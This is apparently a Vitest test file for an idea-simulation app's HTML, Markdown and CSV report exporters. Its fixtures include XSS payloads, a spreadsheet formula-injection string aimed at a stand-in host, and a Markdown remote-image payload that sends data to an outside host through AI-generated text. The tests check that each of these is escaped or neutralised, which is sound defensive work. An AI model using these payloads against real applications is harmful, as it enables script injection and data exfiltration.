import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  buildPersonasCsv, buildReportHtml, buildReportMarkdown, exportFileName, type SimulationExportInput,
} from '@/lib/ideaSimExport';
import type { IdeaBrief, PanelSegment, SegmentCut, SimulationMetrics, SimulationPersona } from '@/lib/ideaSimModel';

const XSS = '<script>alert("xss")</script>';
const IMG = '<img src=x onerror=alert(1)>';

function persona(over: Partial<SimulationPersona>): SimulationPersona {
  return {
    id: 'p0', slotNo: 1, name: 'Maria Souza', bio: 'Mãe de dois, trabalha no centro.', stance: 'curious',
    reactionText: 'Pagaria se entregasse até as 19h.', createdAt: '2026-12-10T12:00:00Z',
    kind: 'b2c', segment: 'maes', age: 34, uf: 'SP', city: 'Campinas', band: 'C', occupation: 'Analista de RH',
    predisposition: 'aberto', attitude: 1, intent: 'provavel_sim', nps: 8, wtpBrl: 39.9, tooExpensiveBrl: 70,
    objectionCategory: 'preco', objectionSeverity: 'contornavel', praiseCategory: 'praticidade',
    profile: {
      bio: 'Mãe de dois, trabalha no centro.', reaction_long: 'Olha, eu janto às pressas toda noite...', main_pain: 'Falta de tempo',
      objection: 'Preço alto pro meu orçamento', praise: 'Economiza tempo', change_mind: 'Um mês grátis', tech_level: 3, archetype: 'Pragmática',
    },
    ...over,
  };
}

const personas: SimulationPersona[] = [
  persona({ id: 'p1', slotNo: 1, name: 'Maria Souza', attitude: 2, stance: 'loves', intent: 'certeza_sim', nps: 10, reactionText: 'Isso resolve minha semana; assinaria hoje.' }),
  persona({ id: 'p2', slotNo: 2, name: XSS, attitude: 1, stance: 'curious', segment: 'autonomos', reactionText: `Gostei ${IMG}` }),
  persona({ id: 'p3', slotNo: 3, name: 'João Pereira', attitude: -2, stance: 'hates', intent: 'certeza_nao', nps: 1, wtpBrl: null,
    reactionText: 'Não pago "assinatura" de comida; cozinho em casa.\nSimples.', objectionSeverity: 'bloqueante' }),
  persona({ id: 'p4', slotNo: 4, name: 'Ana Lima', attitude: -1, stance: 'skeptical', intent: 'provavel_nao', nps: 4, segment: 'autonomos',
    reactionText: '=HYPERLINK("http://mal.example","clique")' }),
  persona({ id: 'p5', slotNo: 5, name: 'Carlos Dias', attitude: 0, stance: 'neutral', intent: 'talvez', nps: 6 }),
];

const segments: PanelSegment[] = [
  { key: 'maes', label: 'Mães que trabalham fora', kind: 'b2c', share: 0.6, description: '', occupations: ['Analista de RH'] },
  { key: 'autonomos', label: 'Autônomos', kind: 'b2c', share: 0.4, description: '', occupations: ['Designer'] },
];

const cut = (key: string, label: string, n: number, pos: number, t2b: number | null): SegmentCut => ({
  key, label, n, positivePct: pos, negativePct: 100 - pos - 10, t2bPct: t2b, nps: 4, wtpMedian: 35,
});

const metrics: SimulationMetrics = {
  n: 200,
  legacy: false,
  sentiment: { positive: 84, neutral: 54, negative: 62, positivePct: 42, neutralPct: 27, negativePct: 31 },
  stance: [
    { key: 'loves', label: 'amou', count: 20, pct: 10 },
    { key: 'curious', label: 'curioso', count: 64, pct: 32 },
    { key: 'neutral', label: 'neutro', count: 54, pct: 27 },
    { key: 'skeptical', label: 'cético', count: 40, pct: 20 },
    { key: 'hates', label: 'odiou', count: 22, pct: 11 },
  ],
  intent: [
    { key: 'certeza_sim', label: 'Com certeza compraria', count: 12, pct: 6 },
    { key: 'provavel_sim', label: 'Provavelmente compraria', count: 30, pct: 15 },
    { key: 'talvez', label: 'Talvez', count: 70, pct: 35 },
    { key: 'provavel_nao', label: 'Provavelmente não', count: 56, pct: 28 },
    { key: 'certeza_nao', label: 'Com certeza não', count: 32, pct: 16 },
  ],
  t2bPct: 21,
  nps: -12,
  npsDist: { promoters: 30, passives: 56, detractors: 114 },
  npsHist: [10, 8, 12, 14, 20, 24, 26, 30, 26, 18, 12],
  wtp: { median: 35, p25: 20, p75: 49.9, count: 200 },
  tooExpensive: { median: 69.9, p25: 50, p75: 90, count: 180 },
  priceBrl: 49.9,
  pfPct: 24.5,
  acceptableRange: { low: 20, high: 69.9 },
  priceCurve: [
    { price: 20, wouldPayPct: 76, tooExpensivePct: 4 },
    { price: 49.9, wouldPayPct: 24.5, tooExpensivePct: 31 },
    { price: 90, wouldPayPct: 6, tooExpensivePct: 74 },
  ],
  blPct: 18,
  severity: [
    { key: 'nenhuma', label: 'Nenhuma', count: 40, pct: 20 },
    { key: 'contornavel', label: 'Contornável', count: 124, pct: 62 },
    { key: 'bloqueante', label: 'Bloqueante', count: 36, pct: 18 },
  ],
  objections: [
    { key: 'preco', label: 'Preço', count: 88, pct: 44 },
    { key: 'confianca', label: 'Confiança', count: 40, pct: 20 },
  ],
  praises: [
    { key: 'praticidade', label: 'Praticidade', count: 96, pct: 48 },
    { key: 'economia', label: 'Economia', count: 30, pct: 15 },
  ],
  bySegment: [cut('maes', 'Mães que trabalham fora', 120, 50, 28), cut('autonomos', 'Autônomos', 80, 30, 10.5)],
  byAge: [cut('25-34', '25-34', 90, 45, 25), cut('35-44', '35-44', 110, 40, 18)],
  byBand: [cut('B', 'B', 60, 48, 30), cut('C', 'C', 140, 39, 17)],
  byRegion: [cut('SE', 'Sudeste', 150, 44, 22)],
  byKind: [cut('b2c', 'B2C', 200, 42, 21)],
  skepticConversionPct: 14.3,
  noisePp: 6.9,
  score: 62,
  scoreParts: { t2b: 21, pf: 24.5, noBlock: 82 },
  recommendation: 'seguir',
  bestSegment: cut('maes', 'Mães que trabalham fora', 120, 50, 28),
  worstSegment: cut('autonomos', 'Autônomos', 80, 30, 10.5),
};

const brief: IdeaBrief = {
  title: 'Marmita Fit por assinatura', one_liner: 'Marmitas saudáveis entregues na semana, por assinatura.',
  problem: 'Falta de tempo para cozinhar', solution: 'Assinatura semanal', target_audience: 'Adultos 25-45 em capitais',
  business_model: 'Assinatura mensal', price_brl: 49.9, price_unit: 'mes', differentials: ['Cardápio por nutricionista'],
  competitors: ['iFood', 'Liv Up'], assumptions: ['Pagam R$ 49,90/mês'], region: 'São Paulo',
};

function input(over: Partial<SimulationExportInput> = {}): SimulationExportInput {
  return {
    title: 'Marmita Fit por assinatura',
    ideaText: 'Marmitas saudáveis por assinatura',
    brief,
    summary: {
      headline: 'Demanda real, preço no limite',
      verdict: `Mães que trabalham fora puxam a demanda. ${XSS}`,
      recommendation: 'seguir',
      recommendation_reason: 'T2B de 21% com PF de 24,5% — testar preço menor.',
      top_objections: ['Preço acima do que pagam hoje', IMG],
      top_praises: ['Economiza tempo no jantar'],
      new_angles: ['Plano família'],
      risks: ['Logística de entrega fria'],
      next_steps: [{ experiment: 'Landing com 2 preços', metric: 'Conversão por preço', why: 'Validar PF' }],
      ideal_customer: 'Mãe de 30-40 anos, classe B/C, capital.',
      pricing_insight: 'Faixa aceitável entre R$ 20 e R$ 69,90.',
      material_coverage: [{ objection: 'Preço', share_pct: 44, covered: 'parcial', note: 'Falta comparar com delivery' }],
    },
    metrics,
    personas,
    segments,
    materials: [{ name: `pitch${XSS}.pdf`, mime: 'application/pdf', size: 1000, path: 'u/idea-simulator/x.pdf', chars: 5000, pages: 4, audience: 'cliente', status: 'ok' }],
    materialReview: { strengths: ['Proposta clara'], gaps: ['Sem prova social'], suggested_edits: ['Adicionar depoimentos'] },
    costUsd: 0.046,
    createdAt: '2026-12-10T15:30:00Z',
    version: 2,
    questions: [{
      id: 'q1', simulationId: 's1', question: `Pagariam R$ 59? ${XSS}`, filter: null, personaIds: ['p1', 'p2'],
      answers: [{ personaId: 'p2', answer: `Depende ${IMG}`, answerStance: 'depende' }],
      summary: { text: 'Metade topa.', sim_pct: 50, nao_pct: 25, depende_pct: 25, key_points: ['Frete pesa'] },
      createdAt: '2026-12-10T16:00:00Z',
    }],
    debates: [{
      id: 'd1', simulationId: 's1', topic: `Preço ${XSS}`, status: 'done', createdAt: '2026-12-10T16:10:00Z',
      participants: [{ personaId: 'p1', side: 'pro' }, { personaId: 'p3', side: 'contra' }],
      rounds: [{ round: 1, turns: [{ personaId: 'p1', text: 'Vale cada centavo.' }, { personaId: 'p3', text: `Não vale ${IMG}` }] }],
      outcome: {
        changes: [{ personaId: 'p3', fromAttitude: -2, toAttitude: -1, reason: 'O plano família ajuda.' }],
        decisiveArgument: 'Tempo economizado', strongestPro: 'Saúde', strongestContra: 'Preço', summary: 'Pró levou vantagem.',
      },
    }],
    ...over,
  };
}

describe('buildReportHtml', () => {
  const html = buildReportHtml(input());

  it('gera documento completo, tema claro, com impressão em cor exata', () => {
    expect(html.startsWith('<!doctype html>')).toBe(true);
    expect(html).toContain('</html>');
    expect(html).toContain('print-color-adjust:exact');
    expect(html).toContain('#1e9162');
    expect(html).toContain('Content-Security-Policy');
  });

  it('escapa todo texto vindo de persona, síntese, material, pergunta e debate', () => {
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;');
    expect(html).toContain('&lt;img src=x onerror=alert(1)&gt;');
    expect(html).toContain('pitch&lt;script&gt;');
  });

  it('traz KPIs, veredito, recomendação e aviso de personas sintéticas', () => {
    expect(html).toContain('Personas sintéticas geradas por IA');
    expect(html).toContain('>62<');
    expect(html).toContain('Seguir');
    expect(html).toContain('42%');
    expect(html).toContain('21%');
    expect(html).toContain('−12');
    expect(html).toContain('R$ 35/mês');
    expect(html).toContain('Demanda real, preço no limite');
    expect(html).toContain('200 personas');
    expect(html).toContain('US$ 0,046');
  });

  it('modo legado não quebra sem intenção/NPS/WTP/score', () => {
    const legacy: SimulationMetrics = {
      ...metrics, legacy: true, intent: null, t2bPct: null, nps: null, npsDist: null, npsHist: null, wtp: null,
      tooExpensive: null, priceBrl: null, pfPct: null, acceptableRange: null, priceCurve: null, blPct: null, severity: null,
      score: null, scoreParts: null, recommendation: null, objections: [], praises: [],
    };
    const out = buildReportHtml(input({ metrics: legacy, brief: null, summary: null, materials: null, materialReview: null, questions: [], debates: [] }));
    expect(out).toContain('simulação legada');
    expect(out).toContain('Veredito ainda não gerado');
    expect(out).not.toContain('NaN');
    expect(out).not.toContain('undefined');
  });
});

describe('buildReportMarkdown', () => {
  const md = buildReportMarkdown(input());

  it('tem cabeçalho, aviso, KPIs e veredito', () => {
    expect(md.startsWith('# Marmita Fit por assinatura')).toBe(true);
    expect(md).toContain('v2');
    expect(md).toContain('200 personas');
    expect(md).toContain('**Aviso:**');
    expect(md).toContain('| Score | 62 | Seguir |');
    expect(md).toContain('| Comprariam (T2B) | 21% |');
    expect(md).toContain('| NPS | −12 |');
    expect(md).toContain('**Demanda real, preço no limite**');
    expect(md).toContain('**Recomendação: Seguir**');
  });

  it('cobre score, segmentos, preço, próximos passos, material, pergunta e debate', () => {
    expect(md).toContain('## Componentes do score');
    expect(md).toContain('| Pagariam o preço da ficha (PF) | 24,5% | 30% |');
    expect(md).toContain('| Mães que trabalham fora | 120 | 50% |');
    expect(md).toContain('**Faixa aceitável:** R$ 20 – R$ 69,90');
    expect(md).toContain('| Landing com 2 preços | Conversão por preço | Validar PF |');
    expect(md).toContain('## Material');
    expect(md).toContain('| Preço | 44% | Parcial |');
    expect(md).toContain('## Perguntas ao grupo');
    expect(md).toContain('## Debates');
    expect(md).toContain('odiou → cético');
  });

  it('citações: positivas e negativas separadas, sem quebrar linha', () => {
    expect(md).toContain('### Mais positivas');
    expect(md).toContain('### Mais negativas');
    expect(md).toContain('> “Isso resolve minha semana; assinaria hoje.”');
    expect(md).toContain('> “Não pago "assinatura" de comida; cozinho em casa. Simples.”');
    const pos = md.indexOf('### Mais positivas');
    const neg = md.indexOf('### Mais negativas');
    expect(md.indexOf('Carlos Dias', pos)).toBe(-1);
    expect(md.indexOf('João Pereira', neg)).toBeGreaterThan(neg);
  });

  it('escapa barra vertical em célula de tabela', () => {
    const out = buildReportMarkdown(input({ summary: { ...input().summary!, next_steps: [{ experiment: 'A | B', metric: 'x', why: 'y' }] } }));
    expect(out).toContain('| A \\| B | x | y |');
  });

  it('neutraliza HTML, autolink, imagem remota e link vindos da IA/material', () => {
    const exfil = '![s](https://x.tld/p?d=piso-149)';
    const out = buildReportMarkdown(input({
      summary: {
        ...input().summary!,
        verdict: `Linha 1 <img src="https://x.tld/a">\nLinha 2 ${exfil}`,
        material_coverage: [{ objection: 'Preço', share_pct: 44, covered: 'parcial', note: '[ver](https://x.tld/c) | <https://x.tld/d>' }],
      },
      materialReview: { strengths: ['Proposta clara'], gaps: [`Sem prova social ${exfil}`], suggested_edits: [] },
    }));
    expect(out).not.toMatch(/<[a-z/!?]/i);
    expect(out).not.toContain('![');
    expect(out).not.toContain('](');
    expect(out).toContain('Linha 1 &lt;img src="https://x.tld/a">\nLinha 2 !\\[s]\\(https://x.tld/p?d=piso-149)');
    expect(out).toContain('- Sem prova social !\\[s]\\(https://x.tld/p?d=piso-149)');
    expect(out).toContain('| [ver]\\(https://x.tld/c) \\| &lt;https://x.tld/d> |');
    expect(out).toContain('&lt;script>alert("xss")&lt;/script>');
  });
});

describe('buildPersonasCsv', () => {
  const csv = buildPersonasCsv(personas, segments);
  const lines = csv.split('\r\n');

  it('começa com BOM, usa ; e cabeçalho PT-BR', () => {
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(lines[0]).toMatch(/^﻿Slot;Nome;Idade;UF;Cidade;Região;Tipo;Segmento;/);
    expect(lines[0]).toContain('Intenção de compra');
  });

  it('uma linha por persona, ordenada por slot, com rótulos e decimal com vírgula', () => {
    const shuffled = [personas[3], personas[0], personas[4], personas[2], personas[1]];
    const rows = buildPersonasCsv(shuffled, segments).split('\r\n').filter(Boolean);
    expect(rows).toHaveLength(personas.length + 1);
    expect(rows[1].startsWith('1;Maria Souza;34;SP;Campinas;Sudeste;B2C;Mães que trabalham fora;C;Analista de RH;Aberto;amou;2;Positivo;Com certeza compraria;10;39,9;70;Preço;Contornável;Praticidade;')).toBe(true);
  });

  it('aspas dobradas e campo entre aspas quando há ; " ou quebra de linha', () => {
    expect(csv).toContain('"Não pago ""assinatura"" de comida; cozinho em casa.\nSimples."');
    expect(csv).toContain('"Isso resolve minha semana; assinaria hoje."');
  });

  it('neutraliza fórmula em texto, mas não em número negativo', () => {
    expect(csv).toContain(`"'=HYPERLINK(""http://mal.example"",""clique"")"`);
    const joao = lines.find((l) => l.startsWith('3;'))!;
    expect(joao).toContain(';-2;Negativo;');
  });

  it('wtp nulo vira célula vazia', () => {
    const joao = lines.find((l) => l.startsWith('3;'))!;
    expect(joao).toContain(';1;;70;');
  });
});

describe('exportFileName', () => {
  afterEach(() => { vi.useRealTimers(); });

  it('slug sem acento + data local + extensão', () => {
    vi.useFakeTimers();
    vi.setSystemTime(new Date(2026, 11, 10, 9, 30));
    expect(exportFileName('Café & Pão: o App!!', 'md')).toBe('cafe-pao-o-app-2026-12-10.md');
    expect(exportFileName('Relatório', '.html')).toBe('relatorio-2026-12-10.html');
    expect(exportFileName('   ', 'csv')).toBe('simulacao-2026-12-10.csv');
  });

  it('corta títulos longos sem hífen sobrando', () => {
    vi.useFakeTimers();
    vi.setSystemTime(new Date(2026, 0, 5));
    const name = exportFileName(`${'palavra '.repeat(20)}fim`, 'md');
    expect(name).toMatch(/^[a-z0-9-]+-2026-01-05\.md$/);
    expect(name).not.toMatch(/--/);
    expect(name.length).toBeLessThanOrEqual(60 + '-2026-01-05.md'.length);
  });
});
